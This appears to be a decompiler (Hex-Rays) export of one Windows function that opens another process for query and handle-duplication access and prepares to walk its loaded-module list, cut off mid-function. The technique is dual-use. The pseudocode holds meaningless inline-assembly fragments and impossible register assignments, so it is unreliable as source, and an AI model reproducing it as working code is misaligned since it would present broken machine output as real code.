// C / Hex-Rays export / saved IDB / unverified pseudocode.
_QWORD *__fastcall Exens_Proc_NtDuplicateObject_QueryInfoProcess_1(__int64 a1, _QWORD *a2)
{
  volatile signed __int32 *v2; // rbx
  __int64 v3; // r12
  __int64 v4; // r13
  __int64 *v5; // r14
  unsigned __int64 v6; // r15
  void *v7; // rdi
  char v8; // si
  bool v9; // zf
  __int64 v10; // rsi
  __int64 v13; // rax
  __int64 v14; // rsi
  __int64 v15; // rax
  void *v16; // rcx
  __int128 v17; // xmm0
  volatile signed __int32 *v18; // rbx
  bool v19; // al
  __int128 v20; // xmm0
  __int128 v21; // xmm1
  __int64 v25; // rax
  __int64 v26; // rax
  char v28; // al
  _OWORD *v29; // rdi
  __int64 v30; // rax
  __int64 v31; // rax
  __int128 v32; // xmm0
  __int64 v33; // rdi
  __int128 v37; // xmm0
  __int64 v38; // rax
  void *v39; // rcx
  __int64 v40; // rax
  __int64 v44; // rdx
  volatile signed __int32 *v45; // rbx
  __int64 v46; // rdx
  __int64 v47; // rcx
  __int64 v48; // rax
  char v49; // r13
  int v50; // edi
  char v51; // cl
  int v52; // ebx
  unsigned int v53; // esi
  _DWORD *v54; // rax
  __int64 v55; // rsi
  char v56; // r8
  unsigned int v59; // ebx
  unsigned int v60; // r15d
  unsigned int v61; // eax
  unsigned int v62; // r12d
  _DWORD *v63; // rax
  char v64; // r9
  unsigned __int16 v67; // cx
  unsigned int v68; // r12d
  unsigned int v69; // eax
  unsigned int v70; // eax
  unsigned __int16 v71; // r9
  unsigned int v74; // r9d
  int v75; // eax
  unsigned int v76; // esi
  __int64 v77; // rbx
  __int64 v78; // rax
  char v79; // dh
  char v82; // sp
  unsigned int v83; // eax
  __int16 v84; // r9
  unsigned int v89; // ebx
  unsigned int v90; // r14d
  unsigned int v91; // r15d
  __int64 v93; // rdx
  unsigned int v95; // r8d
  __int64 v96; // r9
  int v97; // r12d
  _DWORD *v98; // rax
  __int64 v99; // rdx
  unsigned int v100; // r12d
  unsigned int v101; // ecx
  __int64 v102; // r9
  unsigned int v103; // r12d
  __int64 v106; // rdx
  int v109; // r8d
  char v110; // cl
  unsigned int v111; // r12d
  __int64 v113; // r9
  int v114; // eax
  char v116; // r9
  __int128 v122; // xmm0
  __int128 v123; // xmm1
  PPEB_LDR_DATA Ldr; // rbx
  __int64 p_InMemoryOrderModuleList; // rsi
  __int128 *v127; // r8
  char v128; // r11
  __int64 v129; // r15
  char v130; // cl
  char v131; // cl
  __int16 v132; // r9
  unsigned __int16 v134; // r14
  int v136; // edx
  __int64 v137; // rsi
  char v138; // di
  char v140; // r13
  unsigned __int64 v141; // rax
  __int64 v142; // rcx
  __int64 v143; // rdx
  void *v144; // r8
  unsigned __int64 v145; // rax
  __int64 v146; // rcx
  __int64 v147; // rdx
  __int64 v148; // r8
  __int128 *v149; // rdi
  void *v150; // rcx
  __int64 v151; // rcx
  __int128 *v152; // rdi
  __int128 *v153; // rbx
  __int128 *v154; // r13
  unsigned __int64 v155; // rax
  __int128 *v156; // rdx
  __int64 v157; // r9
  unsigned int v158; // r10d
  int v160; // r10d
  int v161; // ebx
  __int128 *v162; // rbx
  unsigned __int64 v163; // rax
  __int64 v164; // rcx
  __int64 v165; // rdx
  void *v166; // r8
  unsigned __int64 v167; // rax
  __int64 v168; // rcx
  __int64 v169; // rdx
  __int64 v170; // r8
  void *v171; // rcx
  __int64 v172; // r8
  unsigned __int16 v173; // r9
  __int64 v174; // rcx
  __int128 *v176; // rbx
  char *v177; // r13
  __int64 v178; // rax
  bool v179; // cl
  __int64 v180; // rax
  __int64 v181; // rcx
  __int64 v182; // rcx
  __int64 v183; // rcx
  __int64 v185; // rax
  __int64 v187; // rcx
  __int128 *v188; // rbx
  __int64 v189; // rdi
  __int64 v190; // r13
  unsigned int v191; // r9d
  __int64 v192; // r10
  unsigned int v193; // r11d
  unsigned int v194; // r9d
  int v195; // r11d
  __int64 v197; // rcx
  __int64 v198; // rcx
  __int64 v199; // rbx
  __int64 v200; // r13
  __int64 v201; // rax
  __int128 v202; // xmm0
  __int128 v203; // xmm1
  char v205; // r8^1
  __int64 *v207; // rdi
  char v208; // di
  __int64 v209; // rax
  __int64 v210; // rsi
  __int64 v211; // rbx
  __int64 v213; // r14
  __int64 v214; // rax
  __int64 v215; // rbx
  _QWORD *v216; // r14
  _QWORD *v217; // rsi
  _QWORD *v220; // r15
  _QWORD *v221; // rdi
  __int64 v222; // r14
  __int64 v223; // rax
  __int64 v224; // rax
  int v225; // ecx
  __int64 v227; // rcx
  __int64 v228; // rdi
  __int64 v229; // r13
  __int64 v230; // r15
  __int64 v231; // rax
  __int128 v232; // xmm0
  __int128 v233; // xmm1
  void *v234; // rax
  __int128 v235; // xmm0
  __int128 v236; // xmm1
  __int64 v237; // rax
  _QWORD *v238; // rdi
  __int64 v239; // r14
  char v241; // dl
  char v242; // dh
  __int64 UInt32; // rcx
  unsigned __int64 v244; // r13
  int v245; // eax
  __int64 (__fastcall **v246)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD); // rax
  __int64 v247; // rbx
  unsigned __int64 v248; // rcx
  unsigned int v250; // r13d
  __int64 v252; // rax
  int v253; // ebx
  __int64 v254; // rax
  __int64 v256; // r8
  __int64 v257; // rdx
  char v258; // cl
  volatile signed __int32 *v259; // rbx
  __int64 v260; // rax
  __int64 v261; // rcx
  __int64 v262; // rax
  __int128 v263; // xmm0
  __int128 v264; // xmm1
  __int64 v267; // rcx
  bool v268; // tt
  char v270; // t0
  __int128 v271; // xmm1
  __int64 v272; // rcx
  __int64 v273; // r14
  __int64 v274; // r13
  int v275; // edi
  int v276; // esi
  unsigned int v277; // edx
  unsigned int v278; // eax
  int v279; // r15d
  unsigned int v280; // r12d
  unsigned int v287; // r12d
  unsigned int v289; // eax
  int v290; // esi
  __int64 v291; // rax
  int v292; // edi
  unsigned int v293; // edx
  char v295; // al
  __int64 v296; // rdx
  __int64 v297; // rax
  int v298; // eax
  __int64 v300; // rdx
  unsigned int v301; // eax
  __int64 v305; // r9
  unsigned __int64 v306; // rbx
  __int64 (__fastcall **v309)(int *, _QWORD, _OWORD *, __int64, int *); // rax
  unsigned __int64 v310; // rcx
  unsigned int v311; // edx
  __int64 v312; // rax
  bool v313; // cf
  PPEB_LDR_DATA v316; // rsi
  struct _LIST_ENTRY *Flink; // r14
  int v318; // eax
  int v319; // ebx
  __int64 v320; // rax
  __int64 v321; // rax
  __int64 v322; // rax
  __int128 v323; // rt0
  char v325; // al
  __int64 v326; // rax
  __int128 v327; // xmm0
  __int128 v328; // xmm1
  volatile signed __int32 *v329; // r14
  void *v330; // rax
  void *v331; // rcx
  __int64 v332; // rax
  char v333; // al
  __int128 v334; // xmm0
  __int64 v335; // rbx
  volatile signed __int32 *v336; // rdi
  bool v337; // al
  __int128 v338; // xmm0
  __int128 v339; // xmm1
  __int64 v341; // rax
  __int64 v342; // rcx
  __int128 v343; // xmm0
  __int128 v344; // xmm6
  __int64 v345; // rax
  __int128 v347; // xmm0
  __int128 v348; // xmm1
  char v349; // r11
  unsigned __int64 v353; // rbx
  unsigned __int64 v354; // rsi
  volatile signed __int32 *v355; // rdi
  __int128 v356; // xmm0
  __int128 v357; // krE0_16
  __int64 v358; // rax
  __int64 v359; // rax
  __int16 v360; // r9
  _QWORD *v361; // rcx
  __int128 v362; // krF0_16
  __int128 v363; // kr100_16
  __int64 v364; // rax
  _QWORD *v365; // rcx
  _QWORD *result; // rax
  __int64 *v368; // r14
  __int64 *v369; // rbx
  __int64 v370; // rax
  __int128 v371; // xmm0
  __int128 v373; // xmm1
  char v374; // r9^1
  _QWORD *v375; // rbx
  _QWORD *v376; // rsi
  unsigned __int8 *v377; // rbx
  __int64 v378; // rax
  unsigned __int64 v379; // rdx
  int v380; // r8d
  unsigned int v384; // ecx
  __int64 v385; // rax
  __int64 v389; // rax
  __int64 v390; // r14
  unsigned int v391; // ecx
  void **v392; // [rsp+40h] [rbp-928h]
  volatile signed __int32 *v393; // [rsp+68h] [rbp-900h]
  _OWORD v394[3]; // [rsp+70h] [rbp-8F8h] BYREF
  char v395[16]; // [rsp+A0h] [rbp-8C8h] BYREF
  __int64 v396; // [rsp+B0h] [rbp-8B8h]
  char v397; // [rsp+118h] [rbp-850h]
  void *v398; // [rsp+128h] [rbp-840h] BYREF
  __int128 v399; // [rsp+130h] [rbp-838h] BYREF
  __int128 v400; // [rsp+140h] [rbp-828h]
  char v401; // [rsp+150h] [rbp-818h]
  int v402; // [rsp+158h] [rbp-810h]
  char v403; // [rsp+15Ch] [rbp-80Ch]
  __int128 v404; // [rsp+160h] [rbp-808h]
  _QWORD *v405; // [rsp+170h] [rbp-7F8h]
  __int64 v406; // [rsp+178h] [rbp-7F0h]
  __int128 v407; // [rsp+180h] [rbp-7E8h] BYREF
  __int128 v408; // [rsp+190h] [rbp-7D8h]
  char v409; // [rsp+1A0h] [rbp-7C8h]
  void *v410; // [rsp+1B0h] [rbp-7B8h] BYREF
  __int128 v411; // [rsp+1B8h] [rbp-7B0h]
  __int128 v412; // [rsp+1C8h] [rbp-7A0h]
  char v413; // [rsp+1D8h] [rbp-790h]
  __int128 v414; // [rsp+1E0h] [rbp-788h] BYREF
  __int128 v415; // [rsp+1F0h] [rbp-778h]
  __int128 v416; // [rsp+200h] [rbp-768h]
  __int128 v417; // [rsp+210h] [rbp-758h] BYREF
  __int128 v418; // [rsp+220h] [rbp-748h]
  __int128 v419; // [rsp+230h] [rbp-738h] BYREF
  __int128 v420; // [rsp+240h] [rbp-728h]
  __int128 v421; // [rsp+250h] [rbp-718h]
  __int128 v422; // [rsp+260h] [rbp-708h]
  __int128 v423; // [rsp+278h] [rbp-6F0h] BYREF
  __int128 v424; // [rsp+288h] [rbp-6E0h]
  char v425; // [rsp+298h] [rbp-6D0h]
  _BYTE v426[40]; // [rsp+2A0h] [rbp-6C8h] BYREF
  __int128 v427; // [rsp+2C8h] [rbp-6A0h]
  __int128 v428; // [rsp+2D8h] [rbp-690h]
  __int128 v429; // [rsp+2E8h] [rbp-680h]
  __int128 v430; // [rsp+2F8h] [rbp-670h]
  unsigned __int16 v431; // [rsp+308h] [rbp-660h]
  int v432; // [rsp+30Ah] [rbp-65Eh]
  __int16 v433; // [rsp+30Eh] [rbp-65Ah]
  __int64 v434; // [rsp+310h] [rbp-658h]
  __int128 v435; // [rsp+318h] [rbp-650h]
  __int128 v436; // [rsp+328h] [rbp-640h]
  __int128 v437; // [rsp+338h] [rbp-630h]
  char v438; // [rsp+348h] [rbp-620h]
  _DWORD v439[3]; // [rsp+349h] [rbp-61Fh]
  __int64 v440; // [rsp+358h] [rbp-610h]
  char v441; // [rsp+3F8h] [rbp-570h]
  int v442; // [rsp+400h] [rbp-568h]
  _OWORD v443[3]; // [rsp+410h] [rbp-558h] BYREF
  _BYTE v444[48]; // [rsp+440h] [rbp-528h] BYREF
  __int128 v445; // [rsp+470h] [rbp-4F8h]
  char v446; // [rsp+4E8h] [rbp-480h]
  __int64 v447; // [rsp+4F8h] [rbp-470h]
  _BYTE v448[152]; // [rsp+500h] [rbp-468h] BYREF
  char v449; // [rsp+598h] [rbp-3D0h]
  _DWORD v450[4]; // [rsp+5A0h] [rbp-3C8h] BYREF
  __int64 v451; // [rsp+5B0h] [rbp-3B8h]
  __int64 v452; // [rsp+5B8h] [rbp-3B0h]
  __int64 v453; // [rsp+5C0h] [rbp-3A8h]
  __int64 v454; // [rsp+5C8h] [rbp-3A0h]
  unsigned __int16 v455; // [rsp+5D0h] [rbp-398h]
  __int64 v456; // [rsp+5D8h] [rbp-390h]
  __int64 v457; // [rsp+5E0h] [rbp-388h]
  __int64 v458; // [rsp+5E8h] [rbp-380h]
  _BYTE v459[144]; // [rsp+5F0h] [rbp-378h] BYREF
  __int128 v460; // [rsp+690h] [rbp-2D8h] BYREF
  __int64 v461; // [rsp+6A0h] [rbp-2C8h]
  unsigned __int64 v462; // [rsp+6A8h] [rbp-2C0h]
  __int128 v463; // [rsp+6B0h] [rbp-2B8h] BYREF
  __int128 v464; // [rsp+6C0h] [rbp-2A8h]
  __int128 v465; // [rsp+6D0h] [rbp-298h] BYREF
  __int128 v466; // [rsp+6E0h] [rbp-288h]
  char v467; // [rsp+6F0h] [rbp-278h]
  __int64 v468; // [rsp+770h] [rbp-1F8h] BYREF
  __int64 v469; // [rsp+778h] [rbp-1F0h]
  __int64 v470; // [rsp+780h] [rbp-1E8h]
  unsigned __int64 v471; // [rsp+788h] [rbp-1E0h]
  char v472; // [rsp+790h] [rbp-1D8h]
  int v473; // [rsp+798h] [rbp-1D0h]
  __int16 v474; // [rsp+79Ch] [rbp-1CCh]
  __int64 v475; // [rsp+7A0h] [rbp-1C8h]
  __int64 v476; // [rsp+7A8h] [rbp-1C0h]
  __int128 v477; // [rsp+7B0h] [rbp-1B8h] BYREF
  __int128 v478; // [rsp+7C0h] [rbp-1A8h]
  char v479; // [rsp+7D0h] [rbp-198h]
  void *v480; // [rsp+7D8h] [rbp-190h] BYREF
  __int64 v481; // [rsp+7E0h] [rbp-188h]
  __int64 v482; // [rsp+7E8h] [rbp-180h]
  unsigned __int64 v483; // [rsp+7F0h] [rbp-178h]
  char v484; // [rsp+7F8h] [rbp-170h]
  char v485[40]; // [rsp+800h] [rbp-168h] BYREF
  __int128 v486; // [rsp+828h] [rbp-140h]
  __int128 v487; // [rsp+838h] [rbp-130h]
  __int128 v488; // [rsp+848h] [rbp-120h]
  __int128 v489; // [rsp+858h] [rbp-110h]
  unsigned __int16 v490; // [rsp+868h] [rbp-100h]
  int v491; // [rsp+86Ah] [rbp-FEh]
  __int16 v492; // [rsp+86Eh] [rbp-FAh]
  __int64 v493; // [rsp+870h] [rbp-F8h]
  __int128 v494; // [rsp+878h] [rbp-F0h]
  __int128 v495; // [rsp+888h] [rbp-E0h]
  __int128 v496; // [rsp+898h] [rbp-D0h]
  char v497; // [rsp+8A8h] [rbp-C0h]
  char v498[7]; // [rsp+8A9h] [rbp-BFh]
  char v499; // [rsp+8B0h] [rbp-B8h]
  __int64 v500; // [rsp+8B8h] [rbp-B0h] BYREF
  __int64 v501; // [rsp+8C0h] [rbp-A8h]
  __int64 v502; // [rsp+8C8h] [rbp-A0h]
  __int64 v503; // [rsp+8D0h] [rbp-98h]
  __int64 v504; // [rsp+8D8h] [rbp-90h]
  _DWORD v505[2]; // [rsp+8E0h] [rbp-88h]
  int v506; // [rsp+8E8h] [rbp-80h] BYREF
  __int16 v507; // [rsp+8ECh] [rbp-7Ch]
  _DWORD v508[2]; // [rsp+8F0h] [rbp-78h]
  __int64 v509; // [rsp+8F8h] [rbp-70h]
  char v510; // [rsp+906h] [rbp-62h]
  char v511; // [rsp+907h] [rbp-61h]
  __int64 v512; // [rsp+908h] [rbp-60h]
  volatile signed __int32 *v513; // [rsp+928h] [rbp-40h]
  __int64 v514; // [rsp+940h] [rbp-28h]
  __int64 v515; // [rsp+948h] [rbp-20h]
  __int64 *v516; // [rsp+950h] [rbp-18h]

  v516 = v5;
  v515 = v4;
  v514 = v3;
  v513 = v2;
  v512 = -2i64;
  v405 = a2;
  if ( *(_BYTE *)(a1 + 116) == 1 )
  {
    LODWORD(v7) = *(_DWORD *)(a1 + 112);
    v444[40] = 1;
    v8 = 1;
LABEL_3:
    *(_DWORD *)v444 = (_DWORD)v7;
    goto LABEL_358;
  }
  v9 = *(_BYTE *)(a1 + 104) == 1;
  v504 = a1;
  if ( v9 && (*(_BYTE *)(a1 + 97) & 0x10) != 0 )
  {
    *(_OWORD *)v444 = 0i64;
    v25 = *(_QWORD *)(a1 + 88);
    if ( v25 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v25 + 8));
      v26 = *(_QWORD *)(a1 + 88);
    }
    else
    {
      v26 = 0i64;
    }
    v39 = *(void **)(a1 + 80);
    v444[40] = 1;
    BYTE8(v443[2]) = 1;
LABEL_311:
    *(_OWORD *)v444 = 0i64;
    goto LABEL_313;
  }
  v10 = a1 + 48;
  if ( *(_BYTE *)(a1 + 72) == 1 && (~*(_DWORD *)v10 & 0x1040) == 0 )
  {
    v485[4] = *(_BYTE *)(a1 + 52);
    _EAX = *(_DWORD *)v10;
    *(_DWORD *)v485 = *(_DWORD *)v10;
    *(_OWORD *)&v485[8] = 0i64;
    _CL = v504;
    __asm { rcr     ah, cl }
    v13 = *(_QWORD *)(v504 + 64);
    if ( v13 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v13 + 8));
      v14 = *(_QWORD *)(v504 + 64);
    }
    else
    {
      v14 = 0i64;
    }
    v33 = *(_QWORD *)(v504 + 56);
    *(_QWORD *)&v485[8] = v33;
    *(_QWORD *)&v485[16] = v14;
    LOBYTE(v486) = 1;
LABEL_59:
    LOBYTE(v427) = 1;
    v2 = (volatile signed __int32 *)&v426[8];
    v426[4] = v485[4];
    *(_DWORD *)v426 = *(_DWORD *)v485;
    *(_OWORD *)&v426[8] = 0i64;
    *(_OWORD *)&v485[8] = 0i64;
    goto LABEL_60;
  }
  v480 = &unk_7FF61F993870;
  Exens_Proc_NtOpenProcess((char)&v480, v394, *(_DWORD *)(v504 + 16), 0x1040u);
  v485[32] = v394[2];
  if ( LOBYTE(v394[2]) == 1 )
  {
    v15 = *((_QWORD *)&v394[0] + 1);
    v16 = *(void **)&v394[0];
    v394[0] = 0i64;
  }
  else
  {
    v17 = v394[1];
    v15 = *((_QWORD *)&v394[0] + 1);
    memset((char *)v394 + 8, 0, 24);
    *(_OWORD *)&v485[16] = v17;
    v16 = &unk_7FF61F98AA68;
  }
  *(_QWORD *)v485 = v16;
  *(_QWORD *)&v485[8] = v15;
  sub_7FF61F3E5FD0(v394);
  if ( v485[32] )
  {
    v5 = *(__int64 **)v485;
    v18 = *(volatile signed __int32 **)&v485[8];
    v419 = *(_OWORD *)v485;
    *(_OWORD *)v485 = 0i64;
    sub_7FF61F3E5FD0(v485);
    if ( !byte_7FF61FA5B8E8 )
      sub_7FF620281EDB(&word_7FF61FA5B8F0);
    if ( word_7FF61FA5B8F0 )
    {
      (*(void (__fastcall **)(__int64 *, _OWORD *, __int64, __int128 *, __int64, _QWORD))(*v5 + 56))(
        v5,
        v394,
        26i64,
        &v465,
        8i64,
        0i64);
      v485[32] = v394[2];
      if ( !LOBYTE(v394[2]) )
      {
        *(_QWORD *)v485 = &unk_7FF61F98AA68;
        v6 = *((_QWORD *)&v394[1] + 1);
        v5 = *(__int64 **)&v394[1];
        *(_QWORD *)&v485[8] = *((_QWORD *)&v394[0] + 1);
        *(_OWORD *)&v485[16] = v394[1];
        v40 = sub_7FF61F55F470(24i64);
        *(_BYTE *)(v40 + 8) = 1;
        __asm { rcr     cl, cl }
        *(_DWORD *)(v40 + 16) = -418917238;
        *(_WORD *)(v40 + 20) = 74;
        *(_QWORD *)v40 = &unk_7FF61F98AA70;
        *(_QWORD *)&v394[0] = v40;
        if ( v5 == (__int64 *)v6 )
        {
          sub_7FF61F225570(&v485[8], v5, v394);
        }
        else
        {
          *(_QWORD *)&v394[0] = 0i64;
          *v5 = v40;
          *(_QWORD *)&v485[16] += 8i64;
        }
        if ( *(_QWORD *)&v394[0] )
          (***(void (__fastcall ****)(_QWORD, __int64))&v394[0])(*(_QWORD *)&v394[0], 1i64);
        v459[32] = 0;
        *(_QWORD *)v459 = &unk_7FF61F98AA68;
        *(_OWORD *)&v459[8] = *(_OWORD *)&v485[8];
        *(_QWORD *)&v459[24] = *(_QWORD *)&v485[24];
        LODWORD(v423) = 81;
        LODWORD(v468) = -1514273378;
        *(_QWORD *)&v414 = 0i64;
        *(_QWORD *)&v394[0] = &v414;
        BYTE8(v394[0]) = 3;
        *(_QWORD *)&v394[1] = &v468;
        *((_QWORD *)&v394[1] + 1) = &v423;
        sub_7FF61F225AF0(v394);
        if ( !(_QWORD)v414 )
        {
          sub_7FF61F2259B0(v394, "NOT FOUND");
          sub_7FF61F7EAA78(v394, &_TI2_AVlogic_error_std__);
LABEL_469:
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        }
        BYTE8(v465) = -127;
        *(_QWORD *)&v465 = &unk_7FF61F98A598;
        LOBYTE(v466) = 3;
        *((_QWORD *)&v466 + 1) = v414;
        sub_7FF61F225100(v485, v459, &v465);
        v202 = *(_OWORD *)&v485[8];
        v203 = *(_OWORD *)&v485[24];
        memset(&v485[8], 0, 32);
        *(_OWORD *)&v444[8] = v202;
        *(_OWORD *)&v444[24] = v203;
        *(_QWORD *)v444 = &unk_7FF61F98A590;
        _EAX = (int)v18;
        v444[40] = 0;
        __asm { rcl     al, 30h }
        *(_QWORD *)v485 = &unk_7FF61F98AA68;
        LOBYTE(_EAX) = _EAX - (__CFSHR__(v205, -81) + 26);
        _EAX = _EAX ^ (1 << _EAX);
        __asm { rcl     eax, 9Ah }
        *(_QWORD *)&v465 = &unk_7FF61F98A598;
        if ( *((_QWORD *)&v466 + 1) )
          (***((void (__fastcall ****)(_QWORD, __int64))&v466 + 1))(*((_QWORD *)&v466 + 1), 1i64);
        if ( (v459[32] & 1) == 0 )
        {
          *(_QWORD *)v459 = &unk_7FF61F98AA68;
          v5 = *(__int64 **)&v459[8];
          if ( *(_QWORD *)&v459[8] )
          {
            v207 = *(__int64 **)&v459[16];
            if ( *(_QWORD *)&v459[8] != *(_QWORD *)&v459[16] )
            {
              do
              {
                if ( *v5 )
                  (**(void (__fastcall ***)(__int64, __int64))*v5)(*v5, 1i64);
                ++v5;
              }
              while ( v5 != v207 );
              v5 = *(__int64 **)&v459[8];
            }
            if ( *(_QWORD *)&v459[24] - (_QWORD)v5 >= 0x1000ui64 )
            {
              if ( (unsigned __int64)v5 - *(v5 - 1) - 8 >= 0x20 )
                sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
              v5 = (__int64 *)*(v5 - 1);
            }
            sub_7FF61F55F4AC(v5);
            v18 = (volatile signed __int32 *)*((_QWORD *)&v419 + 1);
          }
        }
        goto LABEL_29;
      }
      v19 = (_QWORD)v465 != 0i64;
      if ( !v18 )
        goto LABEL_19;
    }
    else
    {
      v19 = 0;
      if ( !v18 )
      {
LABEL_19:
        v18 = 0i64;
LABEL_28:
        *(_DWORD *)v444 = 4160;
        v444[4] = v19;
        *(_QWORD *)&v444[8] = v5;
        *(_QWORD *)&v444[16] = v18;
        v444[40] = 1;
LABEL_29:
        if ( v18 )
        {
          if ( !_InterlockedDecrement(v18 + 2) )
          {
            (**(void (__fastcall ***)(volatile signed __int32 *))v18)(v18);
            if ( !_InterlockedDecrement(v18 + 3) )
              (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v18 + 8i64))(v18);
          }
        }
        goto LABEL_33;
      }
    }
    _InterlockedIncrement(v18 + 2);
    v18 = (volatile signed __int32 *)*((_QWORD *)&v419 + 1);
    v5 = (__int64 *)v419;
    goto LABEL_28;
  }
  LODWORD(v414) = 75;
  LODWORD(v423) = -1514273378;
  *(_QWORD *)&v419 = 0i64;
  *(_QWORD *)v459 = &v419;
  v459[8] = 3;
  *(_QWORD *)&v459[16] = &v423;
  *(_QWORD *)&v459[24] = &v414;
  sub_7FF61F225AF0(v459);
  if ( !(_QWORD)v419 )
  {
    sub_7FF61F2259B0(v459, "NOT FOUND");
    sub_7FF61F7EAA78(v459, &_TI2_AVlogic_error_std__);
    sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
  }
  BYTE8(v465) = -127;
  *(_QWORD *)&v465 = &unk_7FF61F98A598;
  LOBYTE(v466) = 3;
  *((_QWORD *)&v466 + 1) = v419;
  sub_7FF61F225100(v394, v485, &v465);
  v20 = *(_OWORD *)((char *)v394 + 8);
  v21 = *(_OWORD *)((char *)&v394[1] + 8);
  __asm { rcl     cx, cl }
  memset((char *)v394 + 8, 0, 32);
  *(_OWORD *)&v444[8] = v20;
  *(_OWORD *)&v444[24] = v21;
  *(_QWORD *)v444 = &unk_7FF61F98A590;
  v444[40] = 0;
  _AX = (unsigned __int16)&unk_7FF61F98A590 >> v3;
  __asm { rcr     ah, 0B0h }
  *(_QWORD *)&v394[0] = &unk_7FF61F98AA68;
  *(_QWORD *)&v465 = &unk_7FF61F98A598;
  if ( *((_QWORD *)&v466 + 1) )
    (***((void (__fastcall ****)(_QWORD, __int64))&v466 + 1))(*((_QWORD *)&v466 + 1), 1i64);
  sub_7FF61F3E5FD0(v485);
LABEL_33:
  if ( v444[40] )
  {
    _RDX = v504;
    v28 = *(_BYTE *)(v504 + 72);
    *(_BYTE *)(v10 + 4) = v444[4];
    *(_DWORD *)v10 = *(_DWORD *)v444;
    v29 = (_OWORD *)(_RDX + 56);
    if ( v28 == 1 )
    {
      if ( *(_QWORD *)&v444[16] )
      {
        _InterlockedIncrement((volatile signed __int32 *)(*(_QWORD *)&v444[16] + 8i64));
        v30 = *(_QWORD *)&v444[16];
      }
      else
      {
        v30 = 0i64;
        LOWORD(_RDX) = _byteswap_ushort(_RDX) - v6;
      }
      LOWORD(_RDX) = (unsigned __int16)_RDX >> v444[8];
      __asm { rcl     edx, 36h }
      v44 = v504;
      *(_QWORD *)(v504 + 56) = *(_QWORD *)&v444[8];
      v45 = *(volatile signed __int32 **)(v44 + 64);
      *(_QWORD *)(v44 + 64) = v30;
      if ( v45 )
      {
        if ( !_InterlockedDecrement(v45 + 2) )
        {
          (**(void (__fastcall ***)(volatile signed __int32 *))v45)(v45);
          if ( !_InterlockedDecrement(v45 + 3) )
            (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v45 + 8i64))(v45);
        }
      }
    }
    else
    {
      *v29 = 0i64;
      if ( *(_QWORD *)&v444[16] )
      {
        _InterlockedIncrement((volatile signed __int32 *)(*(_QWORD *)&v444[16] + 8i64));
        v38 = *(_QWORD *)&v444[16];
      }
      else
      {
        v38 = 0i64;
      }
      v46 = v504;
      *(_QWORD *)(v504 + 56) = *(_QWORD *)&v444[8];
      *(_QWORD *)(v46 + 64) = v38;
      *(_BYTE *)(v46 + 72) = 1;
    }
    v485[4] = *(_BYTE *)(v10 + 4);
    *(_DWORD *)v485 = *(_DWORD *)v10;
    *(_OWORD *)&v485[8] = 0i64;
    v47 = v504;
    v48 = *(_QWORD *)(v504 + 64);
    if ( v48 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v48 + 8));
      v14 = *(_QWORD *)(v47 + 64);
    }
    else
    {
      v14 = 0i64;
    }
    v33 = *(_QWORD *)v29;
    *(_QWORD *)&v485[8] = v33;
    *(_QWORD *)&v485[16] = v14;
    LOBYTE(v486) = 1;
    sub_7FF61F216BD0(v444);
    goto LABEL_59;
  }
  v31 = sub_7FF61F55F470(32i64);
  *(_BYTE *)(v31 + 8) = -123;
  *(_DWORD *)(v31 + 16) = -1762063649;
  *(_WORD *)(v31 + 20) = 214;
  *(_QWORD *)v31 = &unk_7FF61F993278;
  v459[8] = -123;
  *(_QWORD *)v459 = &unk_7FF61F993860;
  v459[16] = 0;
  *(_QWORD *)&v459[24] = v31;
  sub_7FF61F3E6B90(v394, v459);
  v32 = *(_OWORD *)((char *)&v394[1] + 8);
  v33 = *((_QWORD *)&v394[0] + 1);
  v14 = *(_QWORD *)&v394[1];
  _R14 = (__int16)v5 >> 15;
  memset((char *)v394 + 8, 0, 32);
  __asm { rcr     r14b, 14h }
  _AX = v4 + 14138;
  *(_QWORD *)&v485[8] = v33;
  _BitScanForward(&_ECX, (unsigned int)v395);
  __asm { rcr     ah, 81h }
  LOBYTE(_ECX) = ~(_BYTE)_ECX;
  *(_QWORD *)&v485[16] = v14;
  *(_OWORD *)&v485[24] = v32;
  __asm { rcl     al, cl }
  *(_QWORD *)v485 = &unk_7FF61F993858;
  LOBYTE(v486) = 0;
  *(_QWORD *)&v394[0] = &unk_7FF61F98AA68;
  if ( *(_QWORD *)&v459[24] )
    (***(void (__fastcall ****)(_QWORD, __int64))&v459[24])(*(_QWORD *)&v459[24], 1i64);
  sub_7FF61F216BD0(v444);
  LOBYTE(v427) = 0;
  v2 = (volatile signed __int32 *)&v426[8];
  v37 = *(_OWORD *)&v485[24];
  memset(&v485[8], 0, 32);
  *(_OWORD *)&v426[24] = v37;
  *(_QWORD *)v426 = &unk_7FF61F993858;
LABEL_60:
  *(_QWORD *)&v426[8] = v33;
  *(_QWORD *)&v426[16] = v14;
  sub_7FF61F387EE0(v485);
  if ( !(_BYTE)v427 )
  {
    v78 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v78 + 8) = 1;
    *(_DWORD *)(v78 + 16) = -1762063649;
    *(_WORD *)(v78 + 20) = 225;
    HIBYTE(_DX) = -v79;
    __asm { rcl     dl, 8Dh }
    LOBYTE(_DX) = _DL - ((v79 != 0) + v82);
    __asm { rcr     dx, 83h }
    *(_QWORD *)v78 = &unk_7FF61F98AA70;
    *(_QWORD *)v444 = v78;
    if ( *(_QWORD *)&v426[16] == *(_QWORD *)&v426[24] )
    {
      sub_7FF61F225570(&v426[8], *(_QWORD *)&v426[16], v444);
    }
    else
    {
      *(_QWORD *)v444 = 0i64;
      **(_QWORD **)&v426[16] = v78;
      *(_QWORD *)&v426[16] += 8i64;
    }
    if ( *(_QWORD *)v444 )
      (***(void (__fastcall ****)(_QWORD, __int64))v444)(*(_QWORD *)v444, 1i64);
    v122 = *(_OWORD *)&v426[8];
    v123 = *(_OWORD *)&v426[24];
    memset(&v426[8], 0, 32);
    *(_OWORD *)&v444[8] = v122;
    *(_OWORD *)&v444[24] = v123;
    *(_QWORD *)v444 = &unk_7FF61F993858;
    v444[40] = 0;
    sub_7FF61F387EE0(v426);
    goto LABEL_309;
  }
  v403 = v426[4];
  v402 = *(_DWORD *)v426;
  v404 = *(_OWORD *)&v426[8];
